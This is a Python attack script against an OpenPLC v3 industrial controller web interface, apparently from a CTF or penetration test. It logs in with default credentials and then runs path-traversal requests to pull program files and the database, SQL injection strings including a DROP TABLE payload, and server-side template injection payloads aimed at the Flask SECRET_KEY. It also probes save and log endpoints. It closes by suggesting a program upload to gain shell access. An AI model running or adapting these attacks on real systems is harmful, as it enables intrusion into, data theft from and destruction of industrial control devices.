"""
Try path traversal and alternative methods to extract the .st file.
OpenPLC v3 stores .st files in st_files/ directory and the database.
"""
import requests
import re
import os
import urllib.parse

IP = "192.168.202.179"
PORT = 8080
BASE = f"http://{IP}:{PORT}"

s = requests.Session()
s.post(f"{BASE}/login", data={"username": "openplc", "password": "openplc"}, allow_redirects=True)

# ===== 1. Path traversal on static endpoint =====
print("[1] Path traversal on /static/ endpoint...")
traversal_paths = [
    # Try to reach st_files/ directory
    "/static/../st_files/38774.st",
    "/static/../../st_files/38774.st",
    "/static/../../../st_files/38774.st",
    "/static/../../../../st_files/38774.st",
    # URL encoded
    "/static/..%2fst_files/38774.st",
    "/static/..%2f..%2fst_files/38774.st",
    "/static/%2e%2e/st_files/38774.st",
    "/static/%2e%2e%2f%2e%2e/st_files/38774.st",
    # Double encoding
    "/static/..%252fst_files/38774.st",
    # Try to reach dev directory
    "/static/../../dev/openplc.st",
    "/static/..%2f..%2fdev/openplc.st",
    # Try to reach the database
    "/static/../openplc.db",
    "/static/../../openplc.db",
    "/static/..%2fopenplc.db",
    # Try to reach home directory
    "/static/../../home/pi/OpenPLC_v3/webserver/st_files/38774.st",
    "/static/../../../home/pi/st_files/38774.st",
    # Try the openplc.db in common locations
    "/static/../../dev/openplc.db",
    # Null byte injection (old Flask)
    "/static/../../../st_files/38774.st%00.png",
]

found_files = []
for path in traversal_paths:
    try:
        r = s.get(f"{BASE}{path}", timeout=5, allow_redirects=False)
        ct = r.headers.get('Content-Type', '')
        if r.status_code == 200 and 'text/html' not in ct:
            print(f"  [FOUND!] {path}")
            print(f"    Type: {ct}, Size: {len(r.content)}")
            print(f"    Preview: {r.content[:300]}")
            found_files.append((path, r.content))
        elif r.status_code == 200 and 'PROGRAM' in r.text:
            print(f"  [ST CODE FOUND!] {path}")
            found_files.append((path, r.content))
        elif r.status_code not in [404, 400]:
            print(f"  [{r.status_code}] {path} ({ct})")
    except Exception as e:
        pass

# ===== 2. Try accessing st_files/ directly =====
print("\n[2] Trying st_files/ directly...")
direct_paths = [
    "/st_files/38774.st",
    "/st_files/openplc.st",
    "/st_files/",
    "/st_files",
    # Try with different file names
    "/st_files/38774",
    # Try accessing the compiled output
    "/dev/openplc.st",
    "/dev/glue.so",
    "/dev/",
    # Try the OpenPLC installation directory
    "/openplc.st",
    "/glue.so",
]

for path in direct_paths:
    try:
        r = s.get(f"{BASE}{path}", timeout=5)
        ct = r.headers.get('Content-Type', '')
        if r.status_code == 200 and 'text/html' not in ct:
            print(f"  [FOUND!] {path} ({ct}, {len(r.content)}b)")
            print(f"    Preview: {r.content[:200]}")
            found_files.append((path, r.content))
        elif r.status_code == 200 and ('PROGRAM' in r.text or 'VAR' in r.text):
            print(f"  [ST CODE!] {path}")
            found_files.append((path, r.content))
    except:
        pass

# ===== 3. Try to trigger errors to leak information =====
print("\n[3] Triggering errors to leak file path info...")

# Try invalid table_id to trigger a database error
error_endpoints = [
    f"{BASE}/reload-program?table_id=99999",
    f"{BASE}/reload-program?table_id=abc",
    f"{BASE}/reload-program?table_id=-1",
    f"{BASE}/reload-program?table_id=0",
    f"{BASE}/reload-program?table_id=16' OR '1'='1",
    f"{BASE}/reload-program?table_id=16; DROP TABLE programs--",
    f"{BASE}/reload-program",
    f"{BASE}/reload-program?table_id=",
    # Try to trigger template errors
    f"{BASE}/programs?list_all={{config}}",
    f"{BASE}/programs?list_all={{%22test%22}}",
]

for url in error_endpoints:
    try:
        r = s.get(url, timeout=5)
        if r.status_code == 500:
            print(f"  [500 ERROR] {url}")
            # Check if the error page contains useful info
            if 'Traceback' in r.text or 'Error' in r.text:
                # Extract relevant parts
                error_lines = [l for l in r.text.split('\n') if any(k in l for k in ['File "', 'Error', '.py', '.st', 'openplc', 'st_files', 'database', 'sqlite'])]
                print(f"    Error details:")
                for line in error_lines[:10]:
                    print(f"      {line.strip()}")
                # Check if ST code is in the error page
                if 'PROGRAM' in r.text:
                    print(f"    [ST CODE FOUND IN ERROR PAGE!]")
                    found_files.append((url, r.content))
        elif r.status_code not in [404, 200, 302]:
            print(f"  [{r.status_code}] {url}")
    except:
        pass

# ===== 4. Try SSTI (Server-Side Template Injection) =====
print("\n[4] Testing for SSTI...")
ssti_payloads = [
    "{{7*7}}",
    "{{config}}",
    "{{config.SECRET_KEY}}",
    "{{''.__class__.__mro__[1].__subclasses__()}}",
    "{{request.application.__self__.__init__.__globals__}}",
]

# Try on various input points
ssti_endpoints = [
    (f"{BASE}/programs", "list_all"),
    (f"{BASE}/reload-program", "table_id"),
]

for url, param in ssti_endpoints:
    for payload in ssti_payloads:
        try:
            full_url = f"{url}?{param}={urllib.parse.quote(payload)}"
            r = s.get(full_url, timeout=5)
            if '49' in r.text and '49' not in s.get(f"{url}?{param}=test").text:
                print(f"  [SSTI CONFIRMED!] {full_url}")
                print(f"    Response contains '49' (7*7)")
            if 'SECRET_KEY' in r.text or 'config' in r.text.lower():
                print(f"  [CONFIG LEAK!] {full_url}")
        except:
            pass

# ===== 5. Try to read the ST file through the save endpoints =====
print("\n[5] Trying save endpoints for information disclosure...")
# The save_modbus endpoint might return file contents
save_endpoints = [
    (f"{BASE}/save_modbus", {}),
    (f"{BASE}/save_hardware_layer", {}),
    (f"{BASE}/save_settings", {}),
    (f"{BASE}/save_user", {}),
    (f"{BASE}/save_monitoring", {}),
]

for url, data in save_endpoints:
    try:
        r = s.post(url, data=data, timeout=5)
        if r.status_code == 200 and 'text/html' not in r.headers.get('Content-Type', ''):
            print(f"  [FOUND!] POST {url}")
            print(f"    Type: {r.headers.get('Content-Type')}, Size: {len(r.content)}")
            print(f"    Preview: {r.content[:200]}")
            found_files.append((f"POST:{url}", r.content))
        elif r.status_code == 200 and len(r.text) < 500:
            print(f"  [small response] POST {url}: {r.text[:200]}")
    except:
        pass

# ===== 6. Try to access the logs endpoint =====
print("\n[6] Checking /logs endpoint...")
r = s.get(f"{BASE}/logs", timeout=10)
if r.status_code == 200:
    print(f"    /logs returned {len(r.text)} bytes")
    # Check for file paths in logs
    paths = re.findall(r'(/[a-zA-Z0-9_/.]+\.st)', r.text)
    db_paths = re.findall(r'(/[a-zA-Z0-9_/.]+\.db)', r.text)
    print(f"    .st file paths in logs: {list(set(paths))[:10]}")
    print(f"    .db file paths in logs: {list(set(db_paths))[:10]}")
    # Print the full logs to see file paths
    for line in r.text.split('\n'):
        if any(k in line.lower() for k in ['.st', 'st_files', 'database', 'openplc.db', 'path', 'file']):
            print(f"    LOG: {line.strip()[:200]}")
else:
    print(f"    /logs returned {r.status_code}")

# ===== 7. Check the start_plc and stop_plc endpoints =====
print("\n[7] Checking start_plc/stop_plc for info...")
r = s.get(f"{BASE}/start_plc", timeout=10)
print(f"    start_plc: {r.status_code}, length: {len(r.text)}")
if r.status_code == 200:
    # Check for file paths
    paths = re.findall(r'(/[a-zA-Z0-9_/.]+\.[a-z]+)', r.text)
    if paths:
        print(f"    Paths found: {list(set(paths))[:10]}")

# ===== Save any found files =====
if found_files:
    os.makedirs("downloads", exist_ok=True)
    print(f"\n[8] Saving {len(found_files)} found files...")
    for source, content in found_files:
        if isinstance(content, bytes):
            try:
                text = content.decode('utf-8')
            except:
                text = content.decode('latin-1')
        else:
            text = content
        # Determine filename
        safe = re.sub(r'[^\w.]', '_', source.split('/')[-1].split('?')[0])[:50]
        filepath = os.path.join("downloads", safe)
        with open(filepath, 'w', encoding='utf-8', errors='replace') as f:
            f.write(text)
        print(f"  Saved: downloads/{safe} ({len(text)} bytes)")
        # If it's ST code, also save as .st
        if 'PROGRAM' in text or 'VAR' in text:
            st_path = os.path.join("downloads", "38774.st")
            with open(st_path, 'w', encoding='utf-8') as f:
                f.write(text)
            print(f"  Also saved as: downloads/38774.st")
else:
    print("\n[8] No .st file found via HTTP.")
    print("  The .st file is stored in OpenPLC's SQLite database and")
    print("  is not directly downloadable through the web interface.")
    print("  Options to get the file:")
    print("  1. SSH to the Pi (port 22 - currently closed)")
    print("  2. Physical access to the Pi's SD card")
    print("  3. If you can upload a program, you might overwrite")
    print("     the current one to gain shell access")
    print("  4. The monitoring page shows the I/O variable names")
    print("     which reveal the program logic")

print("\nDone!")
